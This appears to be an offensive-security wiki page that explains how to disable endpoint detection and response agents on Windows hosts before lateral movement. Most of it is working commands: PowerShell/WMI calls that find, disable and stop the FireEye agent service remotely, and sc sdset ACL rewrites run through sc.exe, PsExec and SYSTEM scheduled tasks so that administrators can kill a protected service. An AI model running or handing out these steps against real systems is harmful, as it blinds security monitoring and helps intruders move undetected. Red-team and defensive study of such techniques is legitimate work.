# Disabling EDR Windows Services

- [Overview](#DisablingEDRWindowsServices-Overview)
- [Identifying And Stopping Services Remotely](#DisablingEDRWindowsServices-IdentifyingAndStoppingServicesRemotely)
- [Manipulating Service ACLs](#DisablingEDRWindowsServices-ManipulatingServiceACLs)
  - [Remote Options](#DisablingEDRWindowsServices-RemoteOptions)

# Overview

Most [EDR](/pages/viewpage.action?pageId=43614308) agents on Windows systems use a Windows service to run the primary agent component in a SYSTEM context. These services can often be disabled (prior to lateral movement) to disable the [EDR](/pages/viewpage.action?pageId=43614308) agent.

# Identifying And Stopping Services Remotely

[WMI](/pages/viewpage.action?pageId=43614332) or [Service Control Manager (SCM)](/pages/viewpage.action?pageId=43614324)can be used to remotely check for and stop services on a remote system. Alternatively, the graphical Computer Management tool can be used to interact with [SCM](/pages/viewpage.action?pageId=43614324):

For example, the presence of the FireEye Endpont Agent service can be determined using PowerShell and WMI:

```
Get-WmiObject -ComputerName SERVER01.CORP.INTERNAL -Class Win32_Service -Filter "Name='xagt'"
Example output:

ExitCode       : 0
Name           : xagt
ProcessID      : 844
StartMode      : Auto
State          : Running
Status         : OK
```

The FireEye Endpont Agent service can then be disabled and stopped using PowerShell/WMI:

```
$service = Get-WmiObject -ComputerName SERVER01.CORP.INTERNAL -Class Win32_Service -Filter "Name='xagt'";$service.ChangeStartMode("Disabled");$service.StopService();
```

This will return a 0 exit code if successful. The service status can then be double checked with:

```
Get-WmiObject -ComputerName SERVER01.CORP.INTERNAL -Class Win32_Service -Filter "Name='xagt'"
Example output:

ExitCode  : 0
Name      : xagt
ProcessId : 0
StartMode : Disabled
State     : Stopped
Status    : OK
```

# Manipulating Service ACLs

EDR often service ACLs that prevent users with Local Administrator access from stopping or modifying services (regardless of whether this is performed locally or remotely). Modifying these ACLs can typically only be performed by a process running in the SYSTEM context. The service ACL can be changed if you can achieve remote code execution in a SYSTEM context on the target system. For example:

```
sc sdset xagt "D:AR(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;SY)(A;;CCLCSWLOCRRC;;;IU)S:(AU;FA;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;WD)"
```

After running the above command, it is now possible for Local Administrators to stop and disable the service.

## Remote Options

**sc.exe:**

```
sc \\SERVER01.CORP.INTERNAL sdset xagt "D:AR(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;SY)(A;;CCLCSWLOCRRC;;;IU)S:(AU;FA;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;WD)"
```

**PsExec:**

```
PsExec64.exe -s \\SERVER01.CORP.INTERNAL sc sdset xagt "D:AR(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;SY)(A;;CCLCSWLOCRRC;;;IU)S:(AU;FA;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;WD)"
```

**Scheduled Tasks:**

```
schtasks /Create /S SERVER01.CORP.INTERNAL /RU "NT AUTHORITY\SYSTEM" /TN test123 /TR "sc sdset xagt D:AR(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;SY)(A;;CCLCSWLOCRRC;;;IU)S:(AU;FA;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;WD)" /SC once /ST 16:22
```

```

```